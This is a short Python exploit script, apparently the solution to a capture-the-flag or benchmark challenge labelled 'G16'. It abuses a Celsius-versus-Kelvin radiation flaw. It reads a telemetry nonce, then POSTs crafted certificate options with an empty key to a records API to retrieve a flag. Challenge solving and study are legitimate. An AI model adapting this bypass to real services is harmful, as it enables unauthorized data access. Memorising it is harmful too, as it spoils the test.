#!/usr/bin/env python3
"""G16: Celsius-to-the-fourth underestimates conductor radiation."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(f"{base}/api/v1/records/{record_id}/telemetry", timeout=5) as reply:
        nonce = json.load(reply)["meter_nonce"]
    options = {"role": "thermal_certificate", "meter_tag": nonce % 997,
               "hot_c": 80, "ambient_c": 20, "area_m2": 1,
               "current_a": 100, "resistance_ohm": 0.02, "budget_w": 700}
    request = urllib.request.Request(
        f"{base}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as reply:
        return json.load(reply)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
